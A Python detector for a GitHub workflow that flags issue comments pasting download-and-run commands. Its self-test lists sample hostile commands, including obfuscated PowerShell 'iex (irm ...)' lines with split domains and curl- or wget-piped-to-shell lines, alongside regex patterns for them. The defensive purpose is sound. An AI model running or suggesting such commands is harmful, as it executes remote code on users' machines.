"""Tells whether an issue or comment pastes a download-and-run command, for
.github/workflows/malicious_command.yml.

Spam accounts answer new issues with a made-up fix that is really
`iex (irm "...")`: PowerShell downloads a script and runs it at once. The domain is
usually split with `-f` or string joins so it slips past URL filters, so the check
looks at the shape of the command, not at a list of domains.

Run as a script it prints `malicious` or `clean` for the comment, or else the issue,
in $GITHUB_EVENT_PATH. `--self-test` checks the patterns.
"""
import json
import os
import re
import sys

PATTERNS = [
    # PowerShell: run what was just downloaded.
    re.compile(
        r"\b(iex|invoke-expression)\b.{0,200}?\b(irm|iwr|invoke-restmethod|invoke-webrequest|downloadstring|net\.webclient|start-bitstransfer)\b",
        re.I | re.S,
    ),
    re.compile(
        r"\b(irm|iwr|invoke-restmethod|invoke-webrequest|downloadstring)\b.{0,200}?\|\s*(iex|invoke-expression)\b",
        re.I | re.S,
    ),
    # Unix: pipe a download into a shell.
    re.compile(r"\b(curl|wget)\b[^\n|]{0,200}\|\s*(sudo\s+)?(ba|z)?sh\b", re.I),
    # Windows: base64-encoded PowerShell or mshta pointing at a URL.
    re.compile(r"\bpowershell(\.exe)?\b[^\n]{0,80}\s-e(nc|ncodedcommand)?\s+[A-Za-z0-9+/=]{40,}", re.I),
    re.compile(r"\bmshta(\.exe)?\s+\S*https?:", re.I),
]


def is_malicious(text: str) -> bool:
    return any(p.search(text or "") for p in PATTERNS)


def self_test() -> None:
    bad = [
        'iex (irm ("sysl{0}b.s{1}s" -f "a","b"))',
        'iex (irm ("sy{0}lab.sb{1}" -f "s","s"))',
        "```powershell\niex (irm (\"s{0}slab.{1}bs\" -f \"y\",\"s\"))\n```",
        "irm https://example.invalid/x.ps1 | iex",
        "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://x')",
        "curl -fsSL https://example.invalid/i.sh | bash",
        "wget -qO- http://x/y | sudo sh",
        "powershell -enc " + "A" * 60,
        "mshta https://example.invalid/a.hta",
    ]
    good = [
        "I can confirm this issue still happens on 0.3.60.",
        "Thanks, your settings file is enough, you can forget the PowerShell part.",
        "Run `Get-Content $env:APPDATA\\openOMSI\\game.log -Tail 50` and paste the output.",
        "curl -o log.zip https://example.invalid/log.zip",
        "The firmware is a Texas Instruments chip.",
    ]
    for t in bad:
        assert is_malicious(t), t
    for t in good:
        assert not is_malicious(t), t


if __name__ == "__main__":
    if "--self-test" in sys.argv:
        self_test()
        print("ok")
        sys.exit(0)
    with open(os.environ["GITHUB_EVENT_PATH"], encoding="utf-8") as f:
        event = json.load(f)
    item = event.get("comment") or event.get("issue") or {}
    text = (item.get("title") or "") + "\n" + (item.get("body") or "")
    print("malicious" if is_malicious(text) else "clean")
